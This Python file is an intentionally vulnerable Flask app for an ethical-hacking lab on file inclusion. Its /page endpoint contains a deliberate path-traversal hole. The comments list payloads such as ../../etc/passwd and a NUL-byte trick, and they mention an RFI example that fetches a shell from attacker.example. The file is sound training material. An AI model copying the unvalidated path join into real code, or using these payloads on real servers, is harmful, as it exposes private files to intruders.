#!/usr/bin/env python3
"""
vulnerable_app.py
-----------------

INTENTIONALLY VULNERABLE Flask demo app for an ethical-hacking training
lab (Project #25 - "Exploring File Inclusion Vulnerabilities").

It implements a classic Local File Inclusion (LFI) bug: the value of
the `file` query parameter is concatenated directly onto a base
directory path and then read from disk, with NO validation of what
that value actually is. This is the exact pattern that causes real
LFI vulnerabilities in the wild (and is conceptually identical to how
PHP's `include($_GET['page'])` bugs work).

DO NOT use this pattern in real applications. DO NOT expose this app
to any network you do not fully control. It binds to 127.0.0.1 only,
on purpose, but a determined user could still change that - don't.

Run it with:
    python3 vulnerable_app.py

Then see README.md for example attack requests.
"""

import os

from flask import Flask, Response, request

app = Flask(__name__)

# Base directory that *should* contain all servable pages.
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PAGES_DIR = os.path.join(BASE_DIR, "pages")

INDEX_HTML = """
<!DOCTYPE html>
<html>
<head><title>File Inclusion Lab (VULNERABLE)</title></head>
<body>
  <h1>File Inclusion Lab - Vulnerable Version</h1>
  <p>Try the normal links below, or read the README for attack examples.</p>
  <ul>
    <li><a href="/page?file=about.html">/page?file=about.html</a></li>
    <li><a href="/page?file=contact.html">/page?file=contact.html</a></li>
  </ul>
  <p style="color:red;">
    This app is intentionally vulnerable to Local File Inclusion (LFI).
    Do not expose it to any network other than localhost.
  </p>
</body>
</html>
"""


@app.route("/")
def index():
    return INDEX_HTML


@app.route("/page")
def page():
    """
    VULNERABLE ENDPOINT.

    The developer's intent: "/page?file=about.html" should read and
    return pages/about.html. The bug: the filename comes straight from
    the user and is naively joined onto PAGES_DIR with no validation,
    no use of os.path.basename(), and no check that the resolved path
    is still inside PAGES_DIR.

    As a result, an attacker can supply a path-traversal payload such
    as:
        /page?file=../secret_demo.txt
        /page?file=../../etc/passwd        (classic textbook example
                                             on real Linux systems -
                                             NOT reachable from this
                                             demo's own files, but the
                                             same bug would allow it)

    and the app will happily read and return any file the Flask
    process's OS user has permission to read - including files well
    outside of pages/.

    Historically this exact class of bug has also been abused via:
      - NULL byte tricks (file=secret.txt%00.html) on older PHP/Python
        versions where a NUL byte would truncate the string before a
        hard-coded extension check. Modern Python/Flask reject NUL
        bytes in paths (ValueError), so this demo cannot literally
        reproduce it, but the comment is here because interviewers /
        CTFs still reference it as a classic LFI trick.
    """
    requested = request.args.get("file", "about.html")

    # --- THE VULNERABILITY ---
    # Naive string concatenation with no sanitisation of `requested`.
    # If `requested` contains "../", it walks right out of PAGES_DIR.
    target_path = os.path.join(PAGES_DIR, requested)

    try:
        # Guard only against the NUL-byte crash so the demo doesn't
        # 500 on that particular payload; this is NOT a security fix,
        # it only keeps the process from throwing an unhandled error.
        if "\x00" in requested:
            return Response(
                "Error: embedded NUL byte in filename (old-school LFI "
                "trick - rejected automatically by Python's OS layer, "
                "not by this app's own logic).",
                status=400,
            )

        with open(target_path, "r", encoding="utf-8", errors="replace") as f:
            content = f.read()
        return Response(content, mimetype="text/plain")
    except FileNotFoundError:
        return Response(f"Error: file not found: {requested}", status=404)
    except IsADirectoryError:
        return Response(f"Error: '{requested}' is a directory, not a file.", status=400)
    except PermissionError:
        return Response(f"Error: permission denied reading '{requested}'.", status=403)


@app.route("/rfi-info")
def rfi_info():
    """
    Educational-only endpoint. Remote File Inclusion (RFI) is the more
    dangerous cousin of LFI, where the "file" parameter can be a
    remote URL (e.g. file=http://attacker.example/shell.txt) and the
    vulnerable code then *includes/executes* the fetched content as
    server-side code, not just displays it as text.

    This demo does NOT implement a working RFI-to-RCE exploit:
      1. RFI-to-RCE is essentially a PHP-specific phenomenon, caused
         by PHP's `include()`/`require()` treating a URL as a source
         of PHP *code* to execute, combined with the (now off-by-
         default, largely deprecated) `allow_url_include` /
         `allow_url_fopen` php.ini settings.
      2. Flask/Python has no equivalent "fetch a URL and execute it
         as the app's own code" primitive in ordinary request
         handling, so you cannot faithfully reproduce RFI-to-RCE in a
         small Flask app without writing a *second*, unrelated
         vulnerability (e.g. an `eval()` on fetched text), which would
         teach "don't eval() untrusted input" rather than RFI itself.

    See README.md for the full conceptual explanation.
    """
    return Response(
        "RFI (Remote File Inclusion) is explained conceptually in "
        "README.md. This Flask demo does not implement a working "
        "RFI-to-RCE exploit because that bug class is specific to "
        "misconfigured PHP (allow_url_include), not to Python/Flask.",
        mimetype="text/plain",
    )


if __name__ == "__main__":
    print("=" * 70)
    print(" VULNERABLE file-inclusion demo app")
    print(" Binding to 127.0.0.1 ONLY. Do not change this to 0.0.0.0.")
    print(" Try:  curl 'http://127.0.0.1:5000/page?file=about.html'")
    print(" Try:  curl 'http://127.0.0.1:5000/page?file=../secret_demo.txt'")
    print("=" * 70)
    # host is hard-coded to localhost on purpose - never expose this app.
    app.run(host="127.0.0.1", port=5000, debug=False)
